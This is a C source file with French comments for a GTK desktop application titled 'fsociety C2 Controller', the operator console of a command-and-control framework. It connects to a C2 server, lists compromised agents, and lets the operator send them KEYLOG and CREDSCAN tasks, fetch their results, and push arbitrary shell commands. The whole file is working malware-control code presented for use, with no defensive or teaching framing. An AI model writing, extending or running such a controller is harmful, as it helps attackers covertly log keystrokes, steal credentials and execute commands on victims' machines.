#include <gtk/gtk.h>      // bibliothèque GTK pour l'interface graphique
#include <string.h>       // pour strlen, strcmp, etc.
#include <sys/socket.h>   // pour socket, send, recv
#include <netinet/in.h>   // pour sockaddr_in
#include <arpa/inet.h>    // pour inet_addr
#include <unistd.h>       // pour close

// port du serveur C2 (controller)
#define C2_PORT 5555
#define C2_HOST "127.0.0.1"

// widget global pour la zone de texte (résultats)
GtkWidget *output_view;
// widget global pour la liste des agents
GtkWidget *agent_list;
// widget global pour le champ de saisie de commande custom
GtkWidget *cmd_entry;
// widget global pour stocker l'id de l'agent sélectionné
char selected_agent[64] = {0};

// envoie une commande au serveur et retourne la réponse dans un buffer alloué
char *send_command(const char *cmd)
{
    // création du socket TCP
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == -1) return NULL; // erreur création socket

    // configuration de l'adresse du serveur
    struct sockaddr_in server;
    server.sin_family = AF_INET;                      // protocole IPv4
    server.sin_addr.s_addr = inet_addr(C2_HOST);      // IP du serveur
    server.sin_port = htons(C2_PORT);                 // port en network byte order

    // connexion au serveur
    if (connect(sock, (struct sockaddr *)&server, sizeof(server)) == -1) {
        close(sock);
        return NULL; // échec de connexion
    }

    // envoi de la commande
    send(sock, cmd, strlen(cmd), 0);

    // réception de la réponse dans un buffer de 65Ko
    char *buf = calloc(65536, 1);
    int n = recv(sock, buf, 65535, 0); // lecture de la réponse
    if (n <= 0) {
        free(buf);
        close(sock);
        return NULL; // rien reçu
    }
    buf[n] = '\0'; // fin de chaîne

    close(sock); // fermeture du socket
    return buf;  // retourne la réponse (à libérer par l'appelant)
}

// affiche un texte dans la zone de résultats à droite
void append_output(const char *text)
{
    // récupère le buffer de texte du widget TextView
    GtkTextBuffer *buffer = gtk_text_view_get_buffer(GTK_TEXT_VIEW(output_view));
    // récupère la position de fin du texte
    GtkTextIter end;
    gtk_text_buffer_get_end_iter(buffer, &end);
    // insère le texte à la fin
    gtk_text_buffer_insert(buffer, &end, text, -1);
    gtk_text_buffer_insert(buffer, &end, "\n", -1); // saut de ligne
}

// callback du bouton LIST : demande la liste des agents au serveur
void on_list_clicked(GtkWidget *widget, gpointer data)
{
    (void)widget; (void)data; // paramètres non utilisés

    char *response = send_command("LIST"); // envoi commande LIST
    if (!response) {
        append_output("[!] Impossible de joindre le serveur");
        return;
    }

    // vide la liste actuelle des agents
    GList *children = gtk_container_get_children(GTK_CONTAINER(agent_list));
    for (GList *l = children; l != NULL; l = l->next)
        gtk_widget_destroy(GTK_WIDGET(l->data)); // supprime chaque ligne
    g_list_free(children);

    // affiche la réponse dans la zone de sortie
    append_output("[LIST]");
    append_output(response);

    // ajoute chaque agent dans la listbox
    char *line = strtok(response, "\n"); // découpe par ligne
    while (line) {
        GtkWidget *row = gtk_label_new(line);     // crée un label avec l'id agent
        gtk_list_box_insert(GTK_LIST_BOX(agent_list), row, -1); // ajoute à la liste
        gtk_widget_show(row); // affiche le label
        line = strtok(NULL, "\n"); // ligne suivante
    }

    free(response); // libère la mémoire
}

// callback quand on sélectionne un agent dans la liste
void on_agent_selected(GtkListBox *box, GtkListBoxRow *row, gpointer data)
{
    (void)box; (void)data;
    if (!row) return; // rien sélectionné

    // récupère le label du widget dans la ligne sélectionnée
    GtkWidget *label = gtk_bin_get_child(GTK_BIN(row));
    const char *agent_id = gtk_label_get_text(GTK_LABEL(label));
    // sauvegarde l'agent sélectionné
    strncpy(selected_agent, agent_id, sizeof(selected_agent) - 1);
    append_output("[*] Agent sélectionné : ");
    append_output(selected_agent);
}

// envoie une tâche à l'agent sélectionné
void send_task(const char *task)
{
    if (selected_agent[0] == '\0') {
        append_output("[!] Aucun agent sélectionné"); // pas d'agent choisi
        return;
    }

    // construit la commande : TASK <agent_id> <task>
    char cmd[512] = {0};
    snprintf(cmd, sizeof(cmd), "TASK %s %s", selected_agent, task);

    char *response = send_command(cmd); // envoi au serveur
    if (response) {
        append_output(response);
        free(response);
    }
}

// callback bouton KEYLOG
void on_keylog_clicked(GtkWidget *widget, gpointer data)
{
    (void)widget; (void)data;
    append_output("[*] Envoi KEYLOG...");
    send_task("KEYLOG"); // envoie la tâche KEYLOG
}

// callback bouton CREDSCAN
void on_credscan_clicked(GtkWidget *widget, gpointer data)
{
    (void)widget; (void)data;
    append_output("[*] Envoi CREDSCAN...");
    send_task("CREDSCAN"); // envoie la tâche CREDSCAN
}

// callback bouton RESULT : récupère le résultat de l'agent sélectionné
void on_result_clicked(GtkWidget *widget, gpointer data)
{
    (void)widget; (void)data;
    if (selected_agent[0] == '\0') {
        append_output("[!] Aucun agent sélectionné");
        return;
    }

    // construit la commande RESULT <agent_id>
    char cmd[256] = {0};
    snprintf(cmd, sizeof(cmd), "RESULT %s", selected_agent);

    char *response = send_command(cmd); // envoi au serveur
    if (response) {
        append_output("[RESULT]");
        append_output(response);
        free(response);
    }
}

// callback bouton SEND : envoie la commande custom saisie dans le champ texte
void on_send_clicked(GtkWidget *widget, gpointer data)
{
    (void)widget; (void)data;

    // récupère le texte saisi dans le champ de commande
    const char *cmd = gtk_entry_get_text(GTK_ENTRY(cmd_entry));
    if (strlen(cmd) == 0) return; // rien à envoyer

    send_task(cmd);                            // envoie comme tâche
    gtk_entry_set_text(GTK_ENTRY(cmd_entry), ""); // vide le champ après envoi
}

int main(int argc, char *argv[])
{
    gtk_init(&argc, &argv); // initialise GTK

    // création de la fenêtre principale
    GtkWidget *window = gtk_window_new(GTK_WINDOW_TOPLEVEL);
    gtk_window_set_title(GTK_WINDOW(window), "fsociety C2 Controller"); // titre
    gtk_window_set_default_size(GTK_WINDOW(window), 900, 600);           // taille
    g_signal_connect(window, "destroy", G_CALLBACK(gtk_main_quit), NULL); // fermeture

    // layout principal horizontal (gauche | droite)
    GtkWidget *hbox = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 5);
    gtk_container_add(GTK_CONTAINER(window), hbox);

    // panneau gauche : liste agents + boutons
    GtkWidget *left_panel = gtk_box_new(GTK_ORIENTATION_VERTICAL, 5);
    gtk_box_pack_start(GTK_BOX(hbox), left_panel, FALSE, FALSE, 5);

    // liste des agents
    agent_list = gtk_list_box_new();
    gtk_widget_set_size_request(agent_list, 200, -1); // largeur fixe 200px
    gtk_box_pack_start(GTK_BOX(left_panel), agent_list, TRUE, TRUE, 0);
    // callback sélection d'agent
    g_signal_connect(agent_list, "row-selected", G_CALLBACK(on_agent_selected), NULL);

    // bouton LIST
    GtkWidget *btn_list = gtk_button_new_with_label("LIST agents");
    gtk_box_pack_start(GTK_BOX(left_panel), btn_list, FALSE, FALSE, 0);
    g_signal_connect(btn_list, "clicked", G_CALLBACK(on_list_clicked), NULL);

    // bouton KEYLOG
    GtkWidget *btn_keylog = gtk_button_new_with_label("KEYLOG");
    gtk_box_pack_start(GTK_BOX(left_panel), btn_keylog, FALSE, FALSE, 0);
    g_signal_connect(btn_keylog, "clicked", G_CALLBACK(on_keylog_clicked), NULL);

    // bouton CREDSCAN
    GtkWidget *btn_credscan = gtk_button_new_with_label("CREDSCAN");
    gtk_box_pack_start(GTK_BOX(left_panel), btn_credscan, FALSE, FALSE, 0);
    g_signal_connect(btn_credscan, "clicked", G_CALLBACK(on_credscan_clicked), NULL);

    // bouton RESULT
    GtkWidget *btn_result = gtk_button_new_with_label("RESULT");
    gtk_box_pack_start(GTK_BOX(left_panel), btn_result, FALSE, FALSE, 0);
    g_signal_connect(btn_result, "clicked", G_CALLBACK(on_result_clicked), NULL);

    // panneau droit : zone de sortie + champ commande custom
    GtkWidget *right_panel = gtk_box_new(GTK_ORIENTATION_VERTICAL, 5);
    gtk_box_pack_start(GTK_BOX(hbox), right_panel, TRUE, TRUE, 5);

    // zone de texte scrollable pour afficher les résultats
    GtkWidget *scroll = gtk_scrolled_window_new(NULL, NULL); // scrollbar auto
    gtk_box_pack_start(GTK_BOX(right_panel), scroll, TRUE, TRUE, 0);
    output_view = gtk_text_view_new();                                    // zone texte
    gtk_text_view_set_editable(GTK_TEXT_VIEW(output_view), FALSE);        // lecture seule
    gtk_container_add(GTK_CONTAINER(scroll), output_view);               // dans le scroll

    // champ de saisie commande custom + bouton SEND
    GtkWidget *cmd_box = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 5);
    gtk_box_pack_start(GTK_BOX(right_panel), cmd_box, FALSE, FALSE, 5);
    cmd_entry = gtk_entry_new();                                          // champ texte
    gtk_entry_set_placeholder_text(GTK_ENTRY(cmd_entry), "commande shell..."); // placeholder
    gtk_box_pack_start(GTK_BOX(cmd_box), cmd_entry, TRUE, TRUE, 0);
    GtkWidget *btn_send = gtk_button_new_with_label("SEND");
    gtk_box_pack_start(GTK_BOX(cmd_box), btn_send, FALSE, FALSE, 0);
    g_signal_connect(btn_send, "clicked", G_CALLBACK(on_send_clicked), NULL);

    gtk_widget_show_all(window); // affiche tout
    gtk_main();                  // boucle principale
    return 0;
}